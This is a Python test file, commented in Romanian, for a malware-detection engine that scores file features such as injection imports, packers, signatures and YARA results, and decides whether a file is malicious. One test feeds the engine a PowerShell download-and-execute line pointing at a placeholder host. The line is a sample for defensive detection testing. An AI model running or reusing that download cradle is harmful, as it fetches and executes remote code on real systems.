"""
judge: motorul întreg, de la vectorul T1 la decizie.

Părțile au testele lor; aici se verifică legătura dintre ele, pe vectori
construiți și pe un script real trecut prin extractor. Exemplele de calcul sunt
aceleași ca la ponderi: 5 + 5 = 10, 5 + 5 − 4 = 6, 15 − 4 = 11.
"""

from fractions import Fraction

import pytest

import pdp
from app.analysis import NOTE_TRUNCATED, NOTE_UNREADABLE, Decision, judge
from app.analysis import params
from app.analysis.indicators import YARA
from app.tests.analysis_vectors import make_vector
from pdp.schema import (
    FLAG_EXTENSION_MISMATCH,
    FLAG_TRUNCATED,
    FLAG_UNREADABLE,
    PE_IMP_ALLOC,
    PE_IMP_THREAD,
    PE_IMP_WRITE,
    PE_PACKER_SECTION_NAME,
    PE_SECTION_WX,
    Family,
    Signature,
)

INJECTION = PE_IMP_ALLOC | PE_IMP_WRITE | PE_IMP_THREAD


def injecting_packed_signed_pe():
    return make_vector(
        Family.PE,
        import_flags=INJECTION,
        section_flags=PE_SECTION_WX | PE_PACKER_SECTION_NAME,
        signature=Signature.VALID,
    )


def test_download_and_execute_is_malicious_at_t1_before_yara():
    vector = make_vector(Family.SCRIPT, download_tokens=1, dynamic_exec_tokens=1)
    result = judge(vector)

    assert result.interval.score == result.interval.lower == 10   # 5 + 5
    assert result.interval.unevaluated == (YARA,)
    assert result.decision is Decision.MALICIOUS
    assert result.lit == ("script_descarcare", "script_executie_dinamica")


def test_injecting_packed_signed_pe_scores_six_and_waits_for_yara():
    result = judge(injecting_packed_signed_pe())

    assert result.interval.score == 6                                # 5 + 5 − 4
    assert (result.interval.lower, result.interval.upper) == (6, 21)
    assert result.decision is Decision.ESCALATE
    assert result.lit == (
        "pe_sectiune_wx", "pe_nume_ambalator", "pe_import_injectare",
        "pe_semnatura_valida",
    )


def test_injecting_packed_signed_pe_is_not_detected_once_yara_is_silent():
    result = judge(injecting_packed_signed_pe(), yara=False)

    assert result.interval.lower == result.interval.upper == 6
    assert result.decision is Decision.NOT_DETECTED


def test_a_yara_match_on_a_validly_signed_file_is_malicious():
    vector = make_vector(Family.PE, signature=Signature.VALID)
    result = judge(vector, yara=True)

    assert result.interval.score == 11                               # 15 − 4
    assert result.decision is Decision.MALICIOUS


def test_relaxation_closes_the_signed_pe_early_and_strictness_does_not():
    vector = make_vector(Family.PE, signature=Signature.VALID)

    assert judge(vector).decision is Decision.ESCALATE
    assert judge(vector, alpha=Fraction(3, 4)).decision is Decision.NOT_DETECTED


def test_the_policy_cap_leaves_the_file_undecided():
    result = judge(injecting_packed_signed_pe(), can_escalate=False)

    assert result.decision is Decision.UNDECIDED_UNDER_POLICY


def test_the_robustness_variant_is_the_same_engine_with_another_threshold():
    vector = make_vector(Family.PE, import_flags=INJECTION)

    assert judge(vector, yara=False).decision is Decision.NOT_DETECTED
    low = judge(vector, yara=False, params=params.ROBUSTNESS_LOW)
    assert low.decision is Decision.MALICIOUS
    assert low.params is params.ROBUSTNESS_LOW


def test_an_unreadable_pe_is_judged_on_what_remains_and_says_so():
    vector = make_vector(Family.PE, FLAG_UNREADABLE | FLAG_EXTENSION_MISMATCH)
    result = judge(vector, yara=False)

    assert result.lit == ("extensie_nepotrivita",)
    assert result.interval.score == 5
    assert result.decision is Decision.NOT_DETECTED
    assert result.notes == (NOTE_UNREADABLE,)


def test_a_truncated_file_is_noted_without_changing_the_score():
    plain = judge(make_vector(Family.PE), yara=False)
    truncated = judge(make_vector(Family.PE, FLAG_TRUNCATED), yara=False)

    assert truncated.notes == (NOTE_TRUNCATED,)
    assert truncated.interval == plain.interval


def test_a_file_without_a_family_block_still_gets_an_interval():
    result = judge(make_vector(Family.OTHER))

    assert result.lit == ()
    assert (result.interval.lower, result.interval.upper) == (0, 15)
    assert result.decision is Decision.ESCALATE


def test_a_real_script_through_the_extractor():
    data = b"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')\n"
    result = judge(pdp.decode_vector(pdp.extract_vector(data, "ps1")))

    assert result.family is Family.SCRIPT
    assert result.decision is Decision.MALICIOUS


# --- Garda la intrarea în judge ---------------------------------------------

def test_a_yara_match_list_is_refused_not_read_as_silent():
    # Cazul reprodus cu yara-python 4.5.4: lista din rules.match() dată direct.
    # Înainte de gardă ieșea Decision.NOT_DETECTED.
    with pytest.raises(TypeError, match="Starea lui yara"):
        judge(injecting_packed_signed_pe(), yara=["regula_potrivita"], can_escalate=False)  # type: ignore[arg-type]


@pytest.mark.parametrize("foreign", [b"MZ\x90\x00", "vector", None, {"family": "pe"}])
def test_a_vector_that_is_not_a_t1_vector_is_refused(foreign):
    with pytest.raises(TypeError, match="T1Vector"):
        judge(foreign)


@pytest.mark.parametrize("foreign", ["oracol", 10, None])
def test_parameters_that_are_not_an_engine_parameter_set_are_refused(foreign):
    with pytest.raises(TypeError, match="EngineParams"):
        judge(injecting_packed_signed_pe(), params=foreign)


def test_can_escalate_given_as_a_non_bool_is_refused_through_judge():
    with pytest.raises(TypeError, match="can_escalate"):
        judge(injecting_packed_signed_pe(), can_escalate=[])  # type: ignore[arg-type]
